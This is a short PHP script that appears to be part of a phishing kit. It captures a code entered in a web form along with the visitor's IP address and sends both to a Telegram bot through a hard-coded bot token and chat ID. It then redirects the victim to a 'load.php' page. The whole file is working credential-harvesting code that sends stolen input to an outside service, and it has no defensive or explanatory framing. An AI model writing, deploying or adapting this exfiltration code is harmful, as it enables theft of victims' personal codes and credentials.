<?php
$ip = getenv("REMOTE_ADDR");
$message .= "--------------------\n";
$message .= "PERSO   : ".$_POST['code']."\n";
$message .= "-------------------\n";
$message .= "IP: ".$ip."\n";
$message .= "-----------------------\n";

$token = "8296775971:AAGdRcvDpLdZUGLyyxRJpBwUQqNcQiPHOfA";
$data = [
    'text' => $message,
    'chat_id' => '-4814028289'
];
file_get_contents("https://api.telegram.org/bot$token/sendMessage?" . http_build_query($data) );


header("Location: load.php");?>
?>

